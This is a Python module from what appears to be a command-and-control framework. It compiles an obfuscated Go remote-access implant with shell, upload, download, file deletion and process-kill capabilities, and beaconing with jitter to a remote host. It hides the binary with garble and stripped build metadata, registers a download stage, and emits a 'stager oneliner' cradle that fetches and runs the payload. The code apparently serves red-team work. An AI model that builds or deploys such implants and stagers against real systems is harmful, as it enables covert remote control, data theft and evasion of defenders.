import base64
import json
import tempfile

from consortium.api.models.enums import StageSourceType
from consortium.framework.agents import (
    BaseAgentGenerator,
    BaseAgentGeneratorBuildStep,
)
from consortium.framework.service_exceptions import StagingServiceError
from consortium.framework.signal_exceptions import AgentGeneratorBuildStepRuntimeError
from consortium.framework.utils.container_utils import (
    build_artifact_in_container,
    build_container_image,
    ensure_container_runtime_available,
)

from .staging_cradles import (
    build_stage_url,
    get_cradle_extension,
    render_cradle,
)

ALL_CAPABILITIES: tuple[str, ...] = (
    "cat",
    "cd",
    "cp",
    "delay",
    "disconnect",
    "download",
    "find",
    "grep",
    "head",
    "kill",
    "ls",
    "mv",
    "open",
    "ping",
    "pkill",
    "ps",
    "pwd",
    "rm",
    "shell",
    "sleep",
    "tail",
    "upload",
)


def encode_build_config(parameters: dict) -> str:
    """Encode generator build parameters into an unpadded base64url JSON string.

    Unpadded base64url contains only ``[A-Za-z0-9_-]``, so arbitrary characters
    in hosts or HTTP headers pass safely through ``go``/``garble`` ``-ldflags``
    without whitespace, quote, or ``=`` parsing issues.
    """
    payload = {
        "remote_host": parameters["remote_host"],
        "remote_port": parameters["remote_port"],
        "sleep_time": parameters["sleep_time"],
        "sleep_time_jitter": parameters["sleep_time_jitter"],
        "tasks_url_paths": parameters["tasks_url_paths"],
        "results_url_paths": parameters["results_url_paths"],
        "registration_url_paths": parameters["registration_url_paths"],
        "extra_headers": parameters["extra_headers"],
    }
    if parameters.get("transport") == "ws":
        payload["transport"] = "ws"
        payload["ws_url_paths"] = parameters.get("ws_url_paths", ["/ws"])
    raw = json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def build_ldflags(parameters: dict) -> str:
    encoded = encode_build_config(parameters)
    flags: list[str] = []
    if not parameters.get("debug"):
        flags.extend(["-s", "-w", "-buildid="])
    flags.append(f"-X eula/config.BuildConfigBase64={encoded}")
    return " ".join(flags)


def build_go_tags(parameters: dict) -> list[str]:
    tags: list[str] = []
    if parameters.get("debug"):
        tags.append("debug")
    raw_capabilities = parameters.get("capabilities")
    if isinstance(raw_capabilities, dict):
        for cap in ALL_CAPABILITIES:
            if not raw_capabilities.get(cap, False):
                tags.append(f"no_{cap}")
    return tags


def build_go_command(
    parameters: dict,
    *,
    compiler: str = "garble",
    output_path: str = "agent",
) -> list[str]:
    debug = bool(parameters.get("debug"))
    command = [compiler]
    if not debug and compiler == "garble":
        command.append("-tiny")
    command.append("build")
    tags = build_go_tags(parameters)
    if tags:
        command.extend(["-tags", ",".join(tags)])
    if not debug:
        command.extend(["-trimpath", "-buildvcs=false"])
    command.extend(
        [
            "-ldflags",
            build_ldflags(parameters),
            "-o",
            output_path,
            ".",
        ]
    )
    return command


class SetupDockerContainer(BaseAgentGeneratorBuildStep):
    name = "Setup Docker Container"
    description = "Set up a Docker container to compile the agent with."

    async def build(self, parameters: dict) -> None:
        self.environment.builder_image_tag = await build_container_image(
            self.root_directory / "agent_source"
        )


class BuildAgent(BaseAgentGeneratorBuildStep):
    name = "Build Agent"
    description = "Build the agent within the docker container."

    async def build(self, parameters: dict) -> None:
        # GOOS and GOARCH are read by the go toolchain from the environment, so the
        # one builder image cross compiles for every target.
        self.environment.agent_binary_path = await build_artifact_in_container(
            image_tag=self.environment.builder_image_tag,
            command=build_go_command(parameters),
            artifact_path="/agent_builder/agent",
            output_directory=tempfile.gettempdir(),
            environment={
                "CGO_ENABLED": "0",
                "GOOS": parameters["os"],
                "GOARCH": parameters["arch"],
            },
        )


class ExportAgent(BaseAgentGeneratorBuildStep):
    name = "Export Agent"
    description = "Export the compiled agent binary as a payload"

    async def build(self, parameters: dict) -> None:
        try:
            staged_payload = await self.services.agent_templates_payloads.add_file(
                path=self.environment.agent_binary_path,
                name=parameters["filename"]
                + (".exe" if parameters["os"] == "windows" else ""),
                build_parameters=parameters,
            )  # Moves the file instead of copy so no cleanup is necessary afterwards
        except BaseException:
            self.environment.agent_binary_path.unlink(missing_ok=True)
            raise

        if not parameters["enable_staging"]:
            return

        cradle = parameters["staging_cradle"]
        staging_format = parameters["staging_format"]
        try:
            stage = await self.services.staging.create(
                source_type=StageSourceType.PAYLOAD,
                resource_id=staged_payload.resource_id,
                key=parameters["staging_key"],
                name=f"{parameters['filename']} stage",
                description=(
                    f"Staged Golang Eula agent for {cradle} ({staging_format})."
                ),
                max_downloads=parameters["staging_max_downloads"],
            )
        except StagingServiceError as exc:
            raise AgentGeneratorBuildStepRuntimeError(exc.message) from None

        stage_identifier = stage.key if stage.key is not None else str(stage.stage_id)
        stage_url = build_stage_url(
            host=parameters["staging_host"] or parameters["remote_host"],
            port=(
                parameters["staging_port"]
                if parameters["staging_port"] is not None
                else parameters["remote_port"]
            ),
            url_path_prefix=parameters["staging_url_path_prefix"],
            stage_identifier=stage_identifier,
        )
        cradle_content = render_cradle(
            cradle=cradle,
            staging_format=staging_format,
            stage_url=stage_url,
            is_windows_binary=parameters["os"] == "windows",
        )
        extension = get_cradle_extension(
            cradle=cradle,
            staging_format=staging_format,
        )
        await self.services.agent_templates_payloads.create_file(
            build_parameters=parameters,
            content=cradle_content,
            payload_data={
                "stage_id": str(stage.stage_id),
                "stage_key": stage.key,
                "stage_url": stage_url,
                "staged_payload_id": str(staged_payload.resource_id),
                "staging_cradle": cradle,
                "staging_format": staging_format,
            },
            name=f"{parameters['filename']}_stager{extension}",
        )
        assert self.event_logger is not None
        await self.event_logger.info(
            f"Registered stage '{stage.stage_id}' at {stage_url}"
        )
        if staging_format == "oneliner":
            await self.event_logger.info(f"Stager oneliner: {cradle_content}")


class AgentGenerator(BaseAgentGenerator):
    agent_generator_build_steps = [
        SetupDockerContainer,
        BuildAgent,
        ExportAgent,
    ]

    async def on_started(self) -> None:
        await ensure_container_runtime_available()
